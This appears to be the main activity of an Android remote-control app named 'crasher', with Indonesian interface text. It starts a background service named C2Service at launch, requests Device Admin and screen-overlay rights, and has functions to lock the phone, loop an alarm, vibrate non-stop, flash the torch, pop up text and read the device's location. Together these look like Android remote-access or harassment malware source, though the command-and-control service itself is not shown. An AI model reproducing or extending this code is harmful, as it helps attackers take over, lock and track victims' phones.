package com.azazel.crasher;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.hardware.camera2.CameraManager;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaPlayer;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Vibrator;
import android.provider.Settings;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

public class MainActivity extends Activity {
    private static final int REQ_OVERLAY = 12;
    private static final int REQ_ADMIN = 13;

    private MediaPlayer mp;
    private CameraManager cm;
    private boolean flashOn = false;
    private Handler handler = new Handler(Looper.getMainLooper());
    private TextView statusMsg;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        cm = (CameraManager) getSystemService(CAMERA_SERVICE);

        statusMsg = findViewById(R.id.tvMsg);
        String abi = Build.SUPPORTED_ABIS.length > 0 ? Build.SUPPORTED_ABIS[0] : "?";
        ((TextView) findViewById(R.id.tvConn)).setText("Siap · " + abi);

        findViewById(R.id.btnLock).setOnClickListener(v -> lockDevice());
        findViewById(R.id.btnFlash).setOnClickListener(v -> toggleTorch());
        findViewById(R.id.btnVibrate).setOnClickListener(v -> vibrate());
        findViewById(R.id.btnAlarm).setOnClickListener(v -> toggleAlarm());
        findViewById(R.id.btnText).setOnClickListener(v -> showTextDialog());
        findViewById(R.id.btnGps).setOnClickListener(v -> getLocation());
        
        findViewById(R.id.btnAdmin).setOnClickListener(v -> requestAdmin());
        findViewById(R.id.btnOverlay).setOnClickListener(v -> requestOverlay());
        findViewById(R.id.btnFix).setOnClickListener(v -> requestPerms());

        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(new Intent(this, C2Service.class));
        } else {
            startService(new Intent(this, C2Service.class));
        }
    }

    private void lockDevice() {
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (dpm.isAdminActive(new ComponentName(this, MyDeviceAdmin.class))) {
            dpm.lockNow();
        } else {
            Toast.makeText(this, "Aktifkan Device Admin dulu", Toast.LENGTH_SHORT).show();
            requestAdmin();
        }
    }

    private void toggleTorch() {
        try {
            String id = cm.getCameraIdList()[0];
            cm.setTorchMode(id, !flashOn);
            flashOn = !flashOn;
            statusMsg.setText("Senter: " + (flashOn ? "ON" : "OFF"));
        } catch (Exception e) {}
    }

    private void vibrate() {
        Vibrator v = (Vibrator) getSystemService(VIBRATOR_SERVICE);
        if (v != null) v.vibrate(new long[]{1000, 500, 1000, 500, 1000}, 0);
        statusMsg.setText("Getar aktif");
    }

    private void toggleAlarm() {
        if (mp != null && mp.isPlaying()) {
            mp.stop(); mp.release(); mp = null;
            statusMsg.setText("Alarm mati");
        } else {
            mp = MediaPlayer.create(getApplicationContext(), Settings.System.DEFAULT_ALARM_ALERT_URI);
            mp.setLooping(true);
            mp.start();
            statusMsg.setText("Alarm bunyi...");
        }
    }

    private void showTextDialog() {
        EditText et = new EditText(this);
        et.setHint("Tulis pesan...");
        new AlertDialog.Builder(this)
            .setTitle("Teks Layar")
            .setView(et)
            .setPositiveButton("Kirim", (d, w) -> Toast.makeText(MainActivity.this, et.getText().toString(), Toast.LENGTH_LONG).show())
            .show();
    }

    private void getLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (loc != null) {
                Toast.makeText(this, loc.getLatitude() + ", " + loc.getLongitude(), Toast.LENGTH_LONG).show();
                statusMsg.setText("Lokasi: " + loc.getLatitude() + ", " + loc.getLongitude());
            } else {
                Toast.makeText(this, "Mencari satelit...", Toast.LENGTH_SHORT).show();
            }
        } catch (SecurityException e) {}
    }

    private void requestAdmin() {
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, MyDeviceAdmin.class);
        if (!dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            startActivityForResult(i, REQ_ADMIN);
        } else {
            Toast.makeText(this, "Device Admin sudah aktif", Toast.LENGTH_SHORT).show();
        }
    }

    private void requestOverlay() {
        if (!Settings.canDrawOverlays(this)) {
            startActivityForResult(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName())), REQ_OVERLAY);
        } else {
            Toast.makeText(this, "Overlay sudah aktif", Toast.LENGTH_SHORT).show();
        }
    }

    private void requestPerms() {
        requestPermissions(new String[]{
            android.Manifest.permission.ACCESS_FINE_LOCATION,
            android.Manifest.permission.ACCESS_COARSE_LOCATION,
            android.Manifest.permission.POST_NOTIFICATIONS
        }, 11);
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == REQ_OVERLAY) requestAdmin();
    }

    @Override
    protected void onDestroy() {
        if (mp != null) { mp.stop(); mp.release(); }
        super.onDestroy();
    }
}
